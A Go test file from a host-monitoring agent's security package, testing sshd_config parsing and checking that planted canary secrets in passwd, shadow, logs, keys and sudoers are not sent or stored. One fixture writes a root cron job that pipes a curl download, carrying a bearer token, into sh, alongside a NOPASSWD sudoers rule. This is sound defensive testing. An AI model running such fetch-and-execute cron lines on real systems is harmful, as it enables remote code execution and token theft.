// SPDX-License-Identifier: AGPL-3.0-only

package security

import (
	"context"
	"encoding/json"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/watchlog-light/watchlog/agent/internal/canary"
	"github.com/watchlog-light/watchlog/agent/internal/collectors/procs"
	"github.com/watchlog-light/watchlog/agent/internal/security/pkgs"
)

func TestWhoseLoginsGiveNoShell(t *testing.T) {
	s, err := readSSHD(files(map[string]string{"etc/ssh/sshd_config": `AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/Keys/%u
Include /etc/ssh/sshd_config.d/*.conf
Match Group sftponly,upload* User !ana,*
  ForceCommand internal-sftp -d /in
Match User bastion
  ForceCommand /usr/local/bin/record-shell
Match User backup Address 10.0.0.0/8
  ForceCommand internal-sftp
Match User git
  AuthorizedKeysCommand /opt/gitlab/embedded/service/gitlab-shell/bin/gitlab-shell-authorized-keys-check git %u %k
  AuthorizedKeysCommandUser git
`, "etc/ssh/sshd_config.d/10.conf": "Match User copies\nForceCommand /usr/bin/rrsync -ro /srv\n"}))
	if err != nil {
		t.Fatal(err)
	}
	if got := fmt.Sprint(s.keyFiles()); got != "[.ssh/authorized_keys /etc/ssh/Keys/%u]" {
		t.Errorf("key files %s", got)
	}
	for _, c := range []struct {
		user, groups string
		want         bool
	}{{"shop", "sftponly", true}, {"shop", "users uploaders", true}, {"ana", "sftponly", false}, {"shop", "users", false}, {"bastion", "", false},
		{"backup", "", false}, {"git", "", true}, {"copies", "", true}, {"root", "root", false}} {
		if got := s.forces(c.user, strings.Fields(c.groups)); got != c.want {
			t.Errorf("%s in %q: %v", c.user, c.groups, got)
		}
	}
}

func TestSettingsAsAText(t *testing.T) {
	one, _ := readSSHD(files(map[string]string{"etc/ssh/sshd_config": "Port 22\nPasswordAuthentication no\nAllowUsers ana\nAllowUsers eva\nMatch all\nPermitRootLogin no\n"}))
	same, _ := readSSHD(files(map[string]string{"etc/ssh/sshd_config": "# mine\n\n  port   22\nPasswordAuthentication=no   # why\nAllowUsers ana\nallowusers eva\nMatch all\n\tPermitRootLogin no\n"}))
	other, _ := readSSHD(files(map[string]string{"etc/ssh/sshd_config": "Port 22\nPasswordAuthentication no\nAllowUsers ana\nAllowUsers eva\nMatch all\nPermitRootLogin yes\n"}))
	text, values := one.text()
	if again, _ := same.text(); again != text {
		t.Errorf("only comments and spaces changed:\n%s\n%s", text, again)
	}
	if again, moved := other.text(); again == text || moved["permitrootlogin"] != "yes" {
		t.Errorf("a change wasn't seen: %v", moved)
	}
	if fmt.Sprint(values) != "map[allowusers:ana eva passwordauthentication:no permitrootlogin:no]" {
		t.Errorf("%v", values)
	}
}

// What somebody writes down without changing what sshd does is no change; what has an effect is one.
func TestSettingsAreComparedByWhatTheyMean(t *testing.T) {
	const base = "Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication no\nUsePAM yes\n"
	text := func(main, drop string) (string, map[string]string) {
		t.Helper()
		s, err := readSSHD(files(map[string]string{"etc/ssh/sshd_config": main, "etc/ssh/sshd_config.d/40.conf": drop}))
		if err != nil {
			t.Fatal(err)
		}
		return s.text()
	}
	before, had := text(base, "")
	for _, c := range []struct{ name, main, drop string }{
		{"the defaults written down", base, "Port 22\nPermitTunnel no\nPermitRootLogin prohibit-password\nX11Forwarding NO\nMaxAuthTries 6\nAuthorizedKeysFile .ssh/authorized_keys .ssh/authorized_keys2\n"},
		{"an older name of a default", base, "PermitRootLogin without-password\nChallengeResponseAuthentication yes\n"},
		{"the same once more, below", base + "PasswordAuthentication no\nUsePAM yes\n", ""},
		{"a line that comes too late", base + "PasswordAuthentication yes\n", ""},
	} {
		if now, values := text(c.main, c.drop); now != before || fmt.Sprint(values) != fmt.Sprint(had) {
			t.Errorf("%s: %q %v, it was %q %v", c.name, now, values, before, had)
		}
	}
	for _, c := range []struct{ name, main, drop, key string }{
		// The first line wins, so the default above a stricter line has an effect.
		{"a default above a stricter line", base, "PasswordAuthentication yes\n", "passwordauthentication"},
		{"root with a password", base, "PermitRootLogin yes\n", "permitrootlogin"},
		{"a tunnel", base, "PermitTunnel yes\n", "permittunnel"},
		{"one more port", base, "Port 22\nPort 2222\n", "port"},
		{"another port", base, "Port 2222\n", "port"},
		{"keys from elsewhere", base, "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/all\n", "authorizedkeysfile"},
		{"for one user only", base, "Match User eva\nPasswordAuthentication yes\n", ""},
		{"a stricter line gone", "Include /etc/ssh/sshd_config.d/*.conf\nUsePAM yes\n", "", "passwordauthentication"},
	} {
		now, values := text(c.main, c.drop)
		if now == before {
			t.Errorf("%s: not seen", c.name)
		}
		if c.key != "" && values[c.key] == had[c.key] {
			t.Errorf("%s: %s isn't named: %v", c.name, c.key, values)
		}
	}
}

// A password typed as a name, a key, a command line and a token: none of them is in what the
// machine sends, keeps or logs (docs/security.md).
func TestPlantedSecretsStayInALookAtPeople(t *testing.T) {
	const v = canary.Value
	root := t.TempDir()
	put := func(name, text string) {
		t.Helper()
		p := filepath.Join(root, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	now := time.Now()
	stamp := func(ago time.Duration) string { return now.Add(-ago).Format(time.RFC3339Nano) }
	put("etc/machine-id", "00112233445566778899aabbccddeeff\n")
	put("etc/passwd", "root:x:0:0:"+v+":/root:/bin/bash\nana:x:1000:1000:"+v+":/home/ana:/bin/bash\n")
	put("etc/group", "sudo:x:27:ana\n")
	put("etc/shadow", "root:"+v+":1::::::\n")
	put("etc/ssh/sshd_config", "AllowUsers ana "+v+"\nBanner /etc/"+v+"\nForceCommand /srv/"+v+"\n")
	put("etc/ssh/ssh_host_ed25519_key", v)
	put("etc/sudoers", "ana ALL=(ALL) ALL # "+v+"\n")
	put("var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1\nDescription: "+v+"\n")
	put("var/lib/dpkg/info/sudo.list", "/usr/bin/sudo\n")
	put("proc/modules", "")
	put("home/ana/.bash_history", "mysql -p"+v+"\n")
	put("home/ana/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJx0Tn7Zo1xq3Zz4q6V0kBvZ2mM3Yk0Q1c5m3p7d9f2a "+v+"\n")
	put("var/log/auth.log", strings.Join([]string{
		stamp(5*time.Minute) + " web-1 sshd[70]: Invalid user " + v + " from 203.0.113.9 port 4711",
		stamp(5*time.Minute) + " web-1 sshd[70]: Failed password for invalid user " + v + " from 203.0.113.9 port 4711 ssh2",
		stamp(4*time.Minute) + " web-1 sudo:      ana : TTY=pts/0 ; PWD=/home/ana ; USER=root ; COMMAND=/usr/bin/mysql -p" + v,
		stamp(3*time.Minute) + " web-1 sshd[71]: Accepted publickey for ana from 198.51.100.7 port 4712 ssh2: ED25519-CERT SHA256:x ID " + v + " (serial 0) CA ED25519 SHA256:K+6EEHN8GJY1ogwG0Zeu2UQMjoZwiJad0D2uJDp+Q6g",
		stamp(2*time.Minute) + " web-1 sshd[72]: Received disconnect from 198.51.100.7 port 4712:11: " + v, "",
	}, "\n"))
	db := &pkgs.Database{Root: root}
	l := &Looker{Node: "web-1", Root: os.DirFS(root), Proc: os.DirFS(root + "/proc"), Doors: func() ([]procs.Door, bool) { return nil, true },
		Holes: &Holes{Root: root, Packages: db}, Now: func() time.Time { return now }}
	memory := filepath.Join(root, "var/lib/watchlog-agent/security.json")
	put("var/lib/watchlog-agent/buffer/x", "")
	l.Follow(root, nil, db, memory)
	l.Look(context.Background())
	// Everything that is new is told by its name: so must be nothing that isn't one.
	put("home/ana/.ssh/authorized_keys", `environment="TOKEN=`+v+`" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAx0Tn7Zo1xq3Zz4q6V0kBvZ2mM3Yk0Q1c5m3p7d9f2b `+v+"\n")
	put("etc/cron.d/x", "* * * * * root curl -H 'Authorization: Bearer "+v+"' https://example.com/x | sh\n")
	put("etc/sudoers", "ana ALL=(ALL) NOPASSWD: /srv/"+v+"\n")
	now = now.Add(time.Minute)
	r := l.Look(context.Background())
	tries := l.Tries()
	if len(r.Logins) != 1 || r.Logins[0].User != "ana" || r.Logins[0].Key == "" || len(tries.Who) != 1 || !tries.Who[0].Other || r.Changes == nil ||
		len(r.Changes.Keys) != 1 || r.Changes.Keys[0].Name != "ana" || len(r.Changes.Jobs) != 1 || r.Changes.Sudo.Free != 1 {
		b, _ := json.Marshal([]any{r, tries})
		t.Fatalf("the planted machine wasn't looked at: %s", b)
	}
	sent, err := json.Marshal([]any{r, tries})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(sent), v) {
		t.Errorf("sent: %s", sent)
	}
	kept, err := os.ReadFile(memory)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(kept), v) || strings.Contains(string(kept), "ana") {
		t.Errorf("kept: %s", kept)
	}
	if p := canary.In([]any{r, tries}); p != "" {
		t.Errorf("held in %s", p)
	}
	for _, p := range []string{PartLogins, "users", "keys", "cron", "sudoers", "sshd"} {
		if r.Looked[p] != OK {
			t.Errorf("%s: %s", p, r.Looked[p])
		}
	}
}

func TestWithoutSSHThereAreNoLogins(t *testing.T) {
	root := t.TempDir()
	l := &Looker{Node: "node-1", Root: os.DirFS(root), Proc: os.DirFS(root), Doors: func() ([]procs.Door, bool) { return nil, true }}
	l.Follow(root, fs.FS(os.DirFS(root)), &pkgs.Database{Root: root}, "")
	r := l.Look(context.Background())
	if r.Looked[PartLogins] != WhyAbsent || r.Looked["sshd"] != WhyAbsent || r.Logins != nil {
		t.Errorf("%v", r.Looked)
	}
}
